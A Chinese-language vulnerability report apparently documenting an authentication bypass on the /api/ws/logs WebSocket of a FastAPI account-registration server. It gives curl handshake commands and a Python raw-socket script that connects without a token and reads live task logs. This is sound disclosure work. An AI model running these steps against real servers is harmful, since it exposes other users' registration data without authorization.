# Grok Protocol Register Server 控制台 WebSocket 实时日志通道
# /api/ws/logs —— 服务端「token 非空才校验」→ 省略 query 参数即零凭据接入

## 0. 适用面与指纹
- 应用：FastAPI + uvicorn（响应头 `server: uvicorn`），REST 面 `/api/accounts` 等返回 `{"error":"Unauthorized"}`；`openapi.json` 的 title 形如 `Grok Protocol Register Server v1.0.0`
- 前端 app.js 中：
  `ws = new WebSocket(`${proto}://${location.host}/api/ws/logs?token=${encodeURIComponent(token)}`)`
  消息体 JSON `{task_id, message}` → 直接渲染为 `[task ${data.task_id}] ${data.message}` 到 `#live-logs`
  ⇒ 该通道推送的是**全站注册任务执行日志**
- 关键：`openapi.json` 里**没有** `/api/ws/logs`，也没有任何 WS 路由 ⇒ 该通道既未进文档，也不受文档声明的 HTTPBearer 约束

## 1. 复现（前置：零账号、零 Cookie、零 Authorization、客户端直连，不经任何 mitm 代理）

```bash
T=<目标IP>; P=8080
# 代理环境先清掉：unset http_proxy https_proxy all_proxy；curl 一律 --noproxy '*'

# ── 步骤 1（基线，用于排除假阴性）：plain GET 必然 404
curl -sS --noproxy '*' -i "http://$T:$P/api/ws/logs"
# 期望：HTTP/1.1 404 Not Found
#       server: uvicorn / content-type: application/json
#       {"detail":"Not Found"}
# 注意：FastAPI 的 WS 路由本就不响应普通 GET，据此判「通道不存在」是**假阴性**

# ── 步骤 2（核心判据）：不带 token 参数直接握手
KEY=$(head -c 16 /dev/urandom | base64)
curl -sS --noproxy '*' --http1.1 -i -m 6 \
  -H "Connection: Upgrade" -H "Upgrade: websocket" \
  -H "Sec-WebSocket-Version: 13" -H "Sec-WebSocket-Key: $KEY" \
  -H "Origin: http://$T:$P" \
  "http://$T:$P/api/ws/logs"
# 期望：HTTP/1.1 101 Switching Protocols
#       Upgrade: websocket / Connection: Upgrade
#       Sec-WebSocket-Accept: <base64(SHA1(KEY + 258EAFA5-E914-47DA-95CA-C5AB0DC85B11))>
#       server: uvicorn

# ── 步骤 2b：本地校验 accept 值（排除伪造 101）
python3 - "$KEY" <<'PY'
import sys, hashlib, base64
k = sys.argv[1]; g = "258EAFA5-E914-47DA-95CA-C5AB0DC85B11"
print(base64.b64encode(hashlib.sha1((k + g).encode()).digest()).decode())
PY
# 与响应头 Sec-WebSocket-Accept 逐字节比对，必须一致

# ── 步骤 3（双对照，证明 101 只可能来自真实挂载的路由）
for p in /nope-not-a-ws-path-9f3a /api/ws; do
  curl -sS --noproxy '*' --http1.1 -o /dev/null -w "$p -> %{http_code}\n" -m 6 \
    -H "Connection: Upgrade" -H "Upgrade: websocket" \
    -H "Sec-WebSocket-Version: 13" -H "Sec-WebSocket-Key: $KEY" \
    "http://$T:$P$p"
done
# 期望：两行均 403 Forbidden（该服务对「不存在的 WS 路由」统一回 403）
# 若这里也回 101，则步骤 2 的 101 不能归因于该路由，结论作废

# ── 步骤 4（缺陷机理）：token 非空才校验
#  A 省略参数  /api/ws/logs             → 101，连接保持（静默，15s 无帧）
#  B 空值      /api/ws/logs?token=      → 101，连接保持（静默）
#  C 伪值      /api/ws/logs?token=test  → 101 后立即 close frame：opcode=0x8 len=2 <code=1131>
#  D 只加头    Authorization: Bearer faketoken123 → 仍 101 静默（鉴权只认 query 参数，不认头）
#  ⇒ 服务端逻辑是「若 token 存在则校验」，省略参数即整段鉴权被跳过

# ── 步骤 5（可选，验证数据面）：raw socket 被动读帧，不发送任何 WS 帧
python3 - "$T" "$P" <<'PY'
import socket, sys, base64, os
h, p = sys.argv[1], int(sys.argv[2])
k = base64.b64encode(os.urandom(16)).decode()
s = socket.create_connection((h, p), timeout=10)
s.sendall(("GET /api/ws/logs HTTP/1.1\r\nHost: %s:%d\r\nUpgrade: websocket\r\nConnection: Upgrade\r\n"
           "Sec-WebSocket-Key: %s\r\nSec-WebSocket-Version: 13\r\nOrigin: http://%s:%d\r\n\r\n"
           % (h, p, k, h, p)).encode())
print(s.recv(4096).decode(errors="replace"))    # 看 101 头
s.settimeout(15)
try:
    while True:
        d = s.recv(4096)
        if not d:
            break
        print(d)                                # 只读；opcode=0x1 的帧即日志文本
except socket.timeout:
    print("[timeout] 15s 内无帧（注册队列空闲时的正常表现）")
PY
```

## 2. 判据清单（缺一不可）
1. plain GET → **404**（不是 401/403，也不代表通道不存在）
2. 无 token 握手 → **101**，且 `Sec-WebSocket-Accept` 与本地 SHA1 计算一致（真实 uvicorn 握手）
3. 不存在 WS 路径 → **403**（对照；若也 101 则归因失败）
4. `?token=<非空伪值>` → 101 后 **close 1131**；省略 / `?token=` → 101 且保持静默 ⇒ 「token 非空才校验」成立
5. 重复 3–4 次结果稳定（WS 握手偶被边缘层干扰，单次不成立应重试再判）

## 3. 失败时的常见原因
- **走了 mitm/平台代理**：代理会改写 Upgrade 响应，拿不到 101 或拿到伪造 101 → 必须 `--noproxy '*'` / raw socket 直连
- **只看 plain GET 的 404 就收手**：本类 FastAPI WS 路由最常见的假阴性
- **只看 101 不看 accept**：中间层可能伪造 → 必须做 SHA1 校验
- **不做对照就下结论**：缺「不存在路径 403」对照，无法排除「服务端对所有 Upgrade 一刀 101」
- **带了非空 token**：会立刻被 close(1131)，看起来像「无漏洞」

## 4. 影响边界（如实）
- 已坐实：**匿名可接入全站注册任务实时日志流**，突破同应用 REST 面 `/api/accounts` 的 Unauthorized 边界
- 未坐实：实际推送内容含 email/password/OTP。实测 4 轮 ×12–15s 被动采样（含 `?task_id=1`、`?task_id=1&limit=100`、`?follow=1&history=1` 回放尝试）全部超时零帧 —— 疑因注册队列空闲。数据面损害取决于是否存在运行中的注册任务
- 故定 medium：访问控制缺陷确证可复现，泄露强度依赖运行态

## 5. 原始证据摘要
- 2026-11-12 14:35–14:39 UTC，raw socket 直连（不经代理、串行 ≥1.6s），4/4 次 101；accept 值与本地计算 `MATCH: True`
- `[CTRL1-random-path] /nope-not-a-ws-path-9f3a -> 403`、`[CTRL2-api-ws-prefix] /api/ws -> 403`
- `[A-no-token] 101 静默`、`[B-empty-token] 101 静默`、`[C-fake-token] 101 后 close 1131`、`[CTRL3-hdr] Authorization: Bearer faketoken123 → 101 静默`
- 全程未发送任何 WS 帧、零写、零导出